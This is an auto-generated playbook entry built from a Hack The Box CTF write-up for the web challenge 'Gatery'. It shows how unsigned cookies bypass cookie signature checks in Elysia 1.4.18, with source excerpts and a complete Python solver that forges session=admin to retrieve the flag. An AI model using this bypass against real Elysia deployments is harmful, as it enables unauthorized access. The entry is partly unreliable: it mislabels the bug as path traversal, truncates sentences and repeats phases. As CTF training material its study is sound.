# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-92DFFB6BA51BE8B9`
> Repository: hackthebox/cyber-apocalypse-ctf-2026
> Original path: web/Gatery/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/web/Gatery/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Cyber Apocalypse CTF 2026
**Difficulty:** 

## Description

Gatery 22nd June 2026 Prepared By: lordrukie Challenge Author(s): lordrukie Difficulty: Very Easy

## Concept

The application uses Elysia 1.4.18 even tho at the time of this writing the Elysia version was up to 1.4.29. If we try to search for any vulnerability existed on this specific elysiajs version, we eventually comes across this blog. The blog explain vulnerability in elysiajs regarding of cookie signature validation bypass when elysia are configured with array secrets, which the challenge also did! In order to replicate the finding, we only need to setup new cookie using only a Value and removing the Signature section entirely. So cookie session=admin will pass the authorization gate. We can try supply this cookie on the browser and see that the gate is now opened! Now all we need to do is vis

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- JavaScript and TypeScript source review
- Cookie and session handling concepts

## Tools

python, file

## Phases

### exploitation: Analyzing the source code

First, we locate the flag. The Dockerfile copies flag.txt into the container as /flag.txt. The backend reads that file during startup and stores it in flag. Now we check how the backend returns that value. The /api/flag route only returns the flag when the current session value is inside. So the next goal is reaching the inside state. The /api/gate/enter route performs that transition. It checks for gate authority and then updates the session to inside. Gate authority comes from the session help

Documented artifact:
COPY flag.txt /flag.txt

**Expected:** returns that value.

### exploitation: Analyzing the source code (command 2)

First, we locate the flag. The Dockerfile copies flag.txt into the container as /flag.txt. The backend reads that file during startup and stores it in flag. Now we check how the backend returns that value. The /api/flag route only returns the flag when the current session value is inside. So the next goal is reaching the inside state. The /api/gate/enter route performs that transition. It checks for gate authority and then updates the session to inside. Gate authority comes from the session help

Documented artifact:
const flag = (await Bun.file('/flag.txt').text()).trim()

**Expected:** returns that value.

### exploitation: Analyzing the source code (command 3)

First, we locate the flag. The Dockerfile copies flag.txt into the container as /flag.txt. The backend reads that file during startup and stores it in flag. Now we check how the backend returns that value. The /api/flag route only returns the flag when the current session value is inside. So the next goal is reaching the inside state. The /api/gate/enter route performs that transition. It checks for gate authority and then updates the session to inside. Gate authority comes from the session help

Documented artifact:
.post('/api/flag', ({ cookie, set }) => {
  const session = getSessionValue(cookie)

  if (!session) {
    set.status = 401
    return { ok: false, message: 'Login required' }
  }

  if (session !== 'inside') {
    set.status = 403
    return { ok: false, message: 'Enter the castle first' }
  }

  return { ok: true, flag }
})

**Expected:** returns that value.

### analysis: Finding the vulnerability

The application uses Elysia 1.4.18 even tho at the time of this writing the Elysia version was up to 1.4.29. If we try to search for any vulnerability existed on this specific elysiajs version, we eventually comes across this blog. The blog explain vulnerability in elysiajs regarding of cookie signature validation bypass when elysia are configured with array secrets, which the challenge also did! In order to replicate the finding, we only need to setup new cookie using only a Value and removing

```js
const app = new Elysia({
  cookie: {
    secrets: [sessionSecret],
    sign: [sessionCookie]
  }
})
```

### exploitation: Exploitation

The entire step can be simplified by using following solver script. The solver follows the same flow. 1. We send session=admin so the backend treats us as an authorized gate user. 2. We call /api/gate/enter so the backend moves the session state to inside. 3. We call /api/flag while the session is inside the castle.

```python
import sys
from urllib.parse import urlparse

import requests

base_url = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://127.0.0.1:18080"
hostname = urlparse(base_url).hostname

session = requests.Session()
session.cookies.set("session", "admin", domain=hostname, path="/")

response = session.get(f"{base_url}/api/me")
response.raise_for_status()

response = session.post(f"{base_url}/api/gate/enter", json={})
response.raise_for_status()

response = session.post(f"{base_url}/api/flag", json={})
response.raise_for_status()

print(response.json()["flag"])
```

## Source

- Repository: `hackthebox/cyber-apocalypse-ctf-2026`
- Path: `web/Gatery/README.md`
- Commit: `9f0a3510866870cff3447ad1a21645c1c911d753`
- URL: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/web/Gatery/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
